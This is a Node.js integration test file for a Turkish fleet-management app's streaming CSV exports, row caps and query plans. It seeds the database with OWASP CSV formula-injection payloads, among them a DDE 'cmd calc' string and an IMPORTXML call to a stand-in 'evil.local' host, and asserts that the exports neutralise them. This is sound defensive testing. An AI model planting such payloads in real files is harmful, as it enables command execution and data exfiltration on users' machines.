const { describe, it, before, after } = require('node:test');
const assert = require('node:assert/strict');
const { runMigrations } = require('../scripts/migrate');
const { bugunTR, gunEkleTR } = require('../utils/dateUtils');
const { stopAllRateLimiterCleanups } = require('../middlewares/rateLimiter');
const { buildUnifiedTcoCteQuery } = require('../services/tcoService');
const { buildBudgetMtdQuery } = require('../services/butceService');
const { buildDenetimListQuery } = require('../controllers/denetimController');
const { buildHandoverListQuery } = require('../services/handoverQueryService');
const {
  pool, startTestServer, requestJson, createTestOrg, createTestUser,
  loginUser, takeExternalSnapshot, cleanupTestSuite, resetAllRateLimiters,
} = require('./helpers/pgTestHarness');

const collectPlanNodes = (node, out = []) => {
  if (!node || typeof node !== 'object') return out;
  out.push({ type: node['Node Type'], rel: node['Relation Name'] || null, idx: node['Index Name'] || null });
  for (const child of node.Plans || []) collectPlanNodes(child, out);
  return out;
};

const streamCsvMetrics = async (url, token, markers = []) => {
  if (global.gc) global.gc();
  const baseHeap = process.memoryUsage().heapUsed;
  let peakDelta = 0, firstBytes = null, newlineCount = 0, totalBytes = 0, carry = '';
  const found = new Set(), forbidden = [];
  const res = await fetch(url, { headers: { Authorization: `Bearer ${token}` } });
  const reader = res.body.getReader();
  const dec = new TextDecoder('utf-8', { ignoreBOM: false });
  while (true) {
    const { done, value } = await reader.read();
    if (done) break;
    if (!firstBytes && value.byteLength >= 3) firstBytes = [...value.subarray(0, 3)];
    totalBytes += value.byteLength;
    for (let i = 0; i < value.byteLength; i += 1) if (value[i] === 10) newlineCount += 1;
    const txt = carry + dec.decode(value, { stream: true });
    for (const m of markers) if (txt.includes(m)) found.add(m);
    if (txt.includes('06 E3N ')) forbidden.push('cross-tenant-plate');
    carry = txt.slice(-256);
    peakDelta = Math.max(peakDelta, process.memoryUsage().heapUsed - baseHeap);
  }
  const tail = carry + dec.decode();
  for (const m of markers) if (tail.includes(m)) found.add(m);
  return { status: res.status, headers: res.headers, firstBytes, lineCount: totalBytes > 3 ? newlineCount + 1 : 0, found, forbidden, peakHeapMb: peakDelta / (1024 * 1024) };
};

describe('EVRE 3 — PAKET 2 (E3-P2): 12k–50k+ Akışlı CSV İhracı, Başlık Öncesi Tavan ve 6 Evre 2 PG16 EXPLAIN Kilidi', () => {
  let srv, beforeSnap, orgScale, orgNoise, orgCap, admScale, tokScale, tokCap;
  const today = bugunTR(), winStart = gunEkleTR(today, -89);

  before(async () => {
    await runMigrations(pool);
    await cleanupTestSuite();
    beforeSnap = await takeExternalSnapshot();
    srv = await startTestServer();

    const fullPerms = { yakit: true, bakim: true, finans: true, zimmet: true, envanter: true, ekip: true };
    [orgScale, orgNoise, orgCap] = [await createTestOrg('e3p2Scale'), await createTestOrg('e3p2Noise'), await createTestOrg('e3p2Cap')];
    admScale = await createTestUser({ orgId: orgScale.org_id, role: 'SYSTEM_ADMIN', tag: 'e3sAdm', yetkiler: fullPerms });
    const admNoise = await createTestUser({ orgId: orgNoise.org_id, role: 'SYSTEM_ADMIN', tag: 'e3nAdm', yetkiler: fullPerms });
    const admCap = await createTestUser({ orgId: orgCap.org_id, role: 'SYSTEM_ADMIN', tag: 'e3cAdm', yetkiler: fullPerms });
    const drvScale = await createTestUser({ orgId: orgScale.org_id, role: 'DRIVER', tag: 'e3sDrv', yetkiler: { yakit: true } });
    const drvNoise = await createTestUser({ orgId: orgNoise.org_id, role: 'DRIVER', tag: 'e3nDrv', yetkiler: { yakit: true } });

    tokScale = (await loginUser(srv.baseUrl, admScale.email)).body.token;
    tokCap = (await loginUser(srv.baseUrl, admCap.email)).body.token;

    const scaleVehIds = (await pool.query(
      `INSERT INTO araclar (plaka, kategori, marka, model, yil, guncel_km, guncel_calisma_saati, sayac_tipi, org_id, muayene_tarihi)
       SELECT '34 E3S ' || (100 + g), CASE WHEN g <= 16 THEN 'Çekici' ELSE 'İş Makinesi' END, 'Mercedes-Benz',
              CASE WHEN g = 1 THEN 'Actros; "Heavy", V2' ELSE 'Actros' END, 2025,
              CASE WHEN g <= 16 THEN 50000 ELSE 0 END, CASE WHEN g > 16 THEN 1200 ELSE 0 END,
              CASE WHEN g <= 16 THEN 'KM' ELSE 'SMH' END, $1::int, $2::date
       FROM generate_series(1, 24) AS g RETURNING arac_id`,
      [orgScale.org_id, gunEkleTR(today, 5)]
    )).rows.map((r) => r.arac_id);

    const noiseVehIds = (await pool.query(
      `INSERT INTO araclar (plaka, marka, model, yil, guncel_km, sayac_tipi, org_id)
       SELECT '06 E3N ' || (1000 + g), 'Volvo', 'FH500', 2024, 90000, 'KM', $1::int FROM generate_series(1, 1200) AS g RETURNING arac_id`,
      [orgNoise.org_id]
    )).rows.map((r) => r.arac_id);

    const capVehId = (await pool.query(
      `INSERT INTO araclar (plaka, marka, model, yil, guncel_km, sayac_tipi, org_id) VALUES ('35 E3C 901', 'MAN', 'TGX', 2025, 10000, 'KM', $1::int) RETURNING arac_id`,
      [orgCap.org_id]
    )).rows[0].arac_id;

    await pool.query(
      `INSERT INTO yakitlar (arac_id, yakit_tipi, tarih, litre, tutar, km, fatura_no, notlar, olusturan_user_id)
       SELECT ($1::int[])[1 + (g % 24)], 'Dizel', ($2::date + (g % 80)), 80 + (g % 40), 3600 + (g % 500), 50000 + g,
              CASE g WHEN 1 THEN '=CMD|'' /C calc''!A0' WHEN 2 THEN '+SUM(1,1)' WHEN 3 THEN '-2+3+cmd' ELSE 'FTR-' || g END,
              CASE g WHEN 1 THEN '@IMPORTXML("http://evil.local")' WHEN 2 THEN E'\\t=1' WHEN 3 THEN E'\\r=1' WHEN 4 THEN 'Gebze; "Ağır" Peron, #4' ELSE 'Dolum ' || g END, $3::int
       FROM generate_series(1, 6500) AS g`,
      [scaleVehIds, winStart, admScale.user_id]
    );
    await pool.query(
      `INSERT INTO bakimlar (arac_id, bakim_tipi, tarih, km, maliyet, fatura_no, notlar, olusturan_user_id)
       SELECT ($1::int[])[1 + (g % 24)], 'Periyodik Bakım', ($2::date + (g % 80)), 57000 + g, 5200 + (g % 300), 'BKM-' || g,
              CASE WHEN g = 1 THEN '  =CMD|'' /C calc''!A0' ELSE 'Bakım ' || g END, $3::int FROM generate_series(1, 6500) AS g`,
      [scaleVehIds, winStart, admScale.user_id]
    );
    await pool.query(
      `INSERT INTO is_emirleri (org_id, arac_id, acan_user_id, baslik, kategori, oncelik, durum, servis_adi, red_iptal_nedeni, olusturma_tarihi)
       SELECT $1::int, ($2::int[])[1 + (g % 24)], $3::int,
              CASE g WHEN 1 THEN '=CMD|'' /C calc''!A0' WHEN 2 THEN '@IMPORTXML("http://evil.local")' ELSE 'İş Emri #' || g END,
              'ariza', 'normal', CASE WHEN g <= 15 THEN 'acik' ELSE 'tamamlandi' END,
              CASE g WHEN 1 THEN '+SUM(1,1)' WHEN 2 THEN '-2+3+cmd' WHEN 3 THEN 'Gebze; "Ağır" Servis, A.Ş.' ELSE 'Gebze Servis' END,
              CASE g WHEN 1 THEN E'\\t=1' WHEN 2 THEN E'\\r=1' ELSE NULL END, NOW() - (g || ' minutes')::interval
       FROM generate_series(1, 12500) AS g`,
      [orgScale.org_id, scaleVehIds, admScale.user_id]
    );
    await pool.query(
      `INSERT INTO yakitlar (arac_id, yakit_tipi, tarih, litre, tutar, km, olusturan_user_id)
       SELECT ($1::int[])[1 + (g % 600)], 'Dizel', ($2::date + (g % 80)), 90, 4050, 90000 + g, $3::int FROM generate_series(1, 6000) AS g`,
      [noiseVehIds, winStart, admNoise.user_id]
    );
    await pool.query(
      `INSERT INTO bakimlar (arac_id, bakim_tipi, tarih, km, maliyet, olusturan_user_id)
       SELECT ($1::int[])[1 + (g % 600)], 'Periyodik', ($2::date + (g % 80)), 96000 + g, 4800, $3::int FROM generate_series(1, 4000) AS g`,
      [noiseVehIds, winStart, admNoise.user_id]
    );
    await pool.query(
      `INSERT INTO denetim_kayitlari (org_id, user_id, eylem, varlik_tipi, varlik_id, ozet, olusturma_tarihi)
       SELECT CASE WHEN g % 6 = 0 THEN $1::int ELSE $2::int END, $3::int, 'YAKIT_EKLENDI', 'yakit', g, 'Kayıt #' || g, NOW() - (g || ' minutes')::interval
       FROM generate_series(1, 6000) AS g`,
      [orgScale.org_id, orgNoise.org_id, admScale.user_id]
    );
    await pool.query(
      `INSERT INTO arac_sofor_atamalari (arac_id, sofor_user_id, aktif, atanma_tarihi, teslim_tarihi)
       SELECT CASE WHEN g <= 60 THEN ($1::int[])[1 + (g % 24)] ELSE ($2::int[])[1 + (g % 600)] END,
              CASE WHEN g <= 60 THEN $3::int ELSE $4::int END, FALSE, NOW() - ((g + 10) || ' days')::interval, NOW() - (g || ' days')::interval
       FROM generate_series(1, 4000) AS g`,
      [scaleVehIds, noiseVehIds, drvScale.user_id, drvNoise.user_id]
    );
    await pool.query(
      `INSERT INTO is_emirleri (org_id, arac_id, acan_user_id, baslik, kategori, durum)
       SELECT $1::int, $2::int, $3::int, 'Cap WO #' || g, 'ariza', 'tamamlandi' FROM generate_series(1, 50005) AS g`,
      [orgCap.org_id, capVehId, admCap.user_id]
    );
    await pool.query('ANALYZE');
  });

  after(async () => {
    resetAllRateLimiters();
    stopAllRateLimiterCleanups();
    if (srv) await srv.close();
    await cleanupTestSuite();
    await pool.query('VACUUM (FULL, ANALYZE)');
    const afterSnap = await takeExternalSnapshot();
    await pool.end();
    assert.deepEqual(afterSnap, beforeSnap);
  });

  it('1) 12.000+ satır PG16 imleçli CSV akışı: Uint8Array BOM, tam satır sayısı, 6 OWASP yük nötralizasyonu, heap < 80 MB ve 0 idle-in-tx', async () => {
    const owaspMarkers = ["'=CMD|' /C calc'!A0", "\"'+SUM(1,1)\"", "'-2+3+cmd", "\"'@IMPORTXML(\"\"http://evil.local\"\")\"", "'\t=1", "\"'\r=1\""];
    const filo = await streamCsvMetrics(`${srv.baseUrl}/api/raporlar/export/filo-maliyet?donem_gun=90`, tokScale, ['"Actros; ""Heavy"", V2"']);
    const har = await streamCsvMetrics(`${srv.baseUrl}/api/raporlar/export/hareketler`, tokScale, [...owaspMarkers, '"Gebze; ""Ağır"" Peron, #4"']);
    const wo = await streamCsvMetrics(`${srv.baseUrl}/api/raporlar/export/is-emirleri`, tokScale, [...owaspMarkers, '"Gebze; ""Ağır"" Servis, A.Ş."']);

    for (const r of [filo, har, wo]) {
      assert.equal(r.status, 200);
      assert.deepEqual(r.firstBytes, [0xef, 0xbb, 0xbf]);
      assert.equal(r.headers.get('x-export-limit'), '50000');
      assert.equal(r.forbidden.length, 0);
      assert.ok(r.peakHeapMb < 80, `V8 heap artışı < 80 MB olmalı (${r.peakHeapMb.toFixed(2)} MB)`);
    }
    assert.deepEqual([filo.lineCount, har.lineCount, wo.lineCount], [25, 13001, 12501]);
    for (const m of owaspMarkers) assert.ok(har.found.has(m) && wo.found.has(m), `OWASP nötralizasyonu eksik: ${m}`);
    assert.ok(har.found.has('"Gebze; ""Ağır"" Peron, #4"') && wo.found.has('"Gebze; ""Ağır"" Servis, A.Ş."'));
    assert.equal((await pool.query(`SELECT COUNT(*)::int AS c FROM pg_stat_activity WHERE datname = current_database() AND state LIKE 'idle in transaction%'`)).rows[0].c, 0);
  });

  it('2) > 50.000 satır başlık öncesi tavan (422 EXPORT_ROW_LIMIT_EXCEEDED) ve akış ortası AbortController kopmasında 0 sızıntı', async () => {
    const overRes = await requestJson(srv.baseUrl, '/api/raporlar/export/is-emirleri', { token: tokCap });
    assert.equal(overRes.status, 422);
    assert.equal(overRes.body.code, 'EXPORT_ROW_LIMIT_EXCEEDED');

    const ac = new AbortController();
    const res = await fetch(`${srv.baseUrl}/api/raporlar/export/hareketler`, { headers: { Authorization: `Bearer ${tokScale}` }, signal: ac.signal });
    const reader = res.body.getReader();
    assert.equal((await reader.read()).done, false);
    ac.abort();
    await reader.cancel().catch(() => null);
    await new Promise((r) => setTimeout(r, 60));

    const [idleRes, curRes] = await Promise.all([
      pool.query(`SELECT COUNT(*)::int AS c FROM pg_stat_activity WHERE datname = current_database() AND state LIKE 'idle in transaction%'`),
      pool.query(`SELECT COUNT(*)::int AS c FROM pg_cursors`),
    ]);
    assert.equal(idleRes.rows[0].c, 0);
    assert.equal(curRes.rows[0].c, 0);
  });

  it('3) Sentetik yük + ANALYZE sonrası 6 Evre 2 yüzeyinde deterministik EXPLAIN (ANALYZE, BUFFERS, FORMAT JSON) plan ve süre kilidi', async () => {
    const denetimQ = buildDenetimListQuery(orgScale.org_id, { baslangicGun: winStart, bitisGun: today, limit: 50, offset: 0 });
    const handoverQ = buildHandoverListQuery({ user_id: admScale.user_id, org_id: orgScale.org_id, role: 'SYSTEM_ADMIN' }, { limit: 50, offset: 0 });
    const surfaces = [
      { name: 'actionCenterService', maxMs: 2.5, params: [orgScale.org_id], sql: `SELECT ie.is_emri_id, ie.arac_id, ie.baslik, a.plaka FROM is_emirleri ie INNER JOIN araclar a ON a.arac_id = ie.arac_id WHERE (a.org_id = $1) AND ie.org_id = $1 AND a.arsivlendi_mi = FALSE AND ie.durum = 'acik' ORDER BY CASE ie.oncelik WHEN 'kritik' THEN 0 ELSE 1 END, ie.olusturma_tarihi ASC` },
      { name: 'butceService', maxMs: 15, params: [orgScale.org_id, gunEkleTR(today, -30), today], sql: buildBudgetMtdQuery('a.org_id = $1', 'AND a.arsivlendi_mi = FALSE', 2, 3) },
      { name: 'tcoService', maxMs: 15, params: [orgScale.org_id, winStart, today], sql: buildUnifiedTcoCteQuery('a.org_id = $1', 2, 3, false) },
      { name: 'raporQueryService', maxMs: 15, params: [orgScale.org_id, winStart, today], sql: `WITH erisebilir AS NOT MATERIALIZED (SELECT a.arac_id, a.sayac_tipi FROM araclar a WHERE (a.org_id = $1) AND a.arsivlendi_mi = FALSE) SELECT TO_CHAR(date_trunc('month', y.tarih), 'YYYY-MM') AS ay, ROUND(COALESCE(SUM(y.tutar), 0), 2)::numeric AS toplam_yakit FROM erisebilir ea CROSS JOIN LATERAL (SELECT y2.tarih, y2.tutar FROM yakitlar y2 WHERE y2.arac_id = ea.arac_id AND y2.tarih >= $2::date AND y2.tarih <= $3::date OFFSET 0) y GROUP BY 1` },
      { name: 'denetimController', maxMs: 2.5, params: denetimQ.listParams, sql: denetimQ.listSql },
      { name: 'handoverQueryService', maxMs: 2.5, params: handoverQ.listParams, sql: handoverQ.listSql },
    ];
    const multiTenantFactTables = new Set(['araclar', 'yakitlar', 'bakimlar', 'is_emirleri', 'denetim_kayitlari', 'arac_sofor_atamalari']);
    for (const s of surfaces) {
      await pool.query(s.sql, s.params);
      const plan = (await pool.query(`EXPLAIN (ANALYZE, BUFFERS, FORMAT JSON) ${s.sql}`, s.params)).rows[0]['QUERY PLAN'][0];
      const nodes = collectPlanNodes(plan.Plan);
      assert.equal(nodes.some((n) => /Index|Bitmap/.test(n.type)), true, `${s.name} indeks taraması seçmeli`);
      assert.equal(nodes.filter((n) => n.type === 'Seq Scan' && multiTenantFactTables.has(n.rel)).length, 0, `${s.name} kiracı-dışı Seq Scan yapmamalı`);
      assert.ok(plan['Execution Time'] < s.maxMs, `${s.name} Execution Time (${plan['Execution Time']} ms) < ${s.maxMs} ms olmalı`);
    }
  });
});
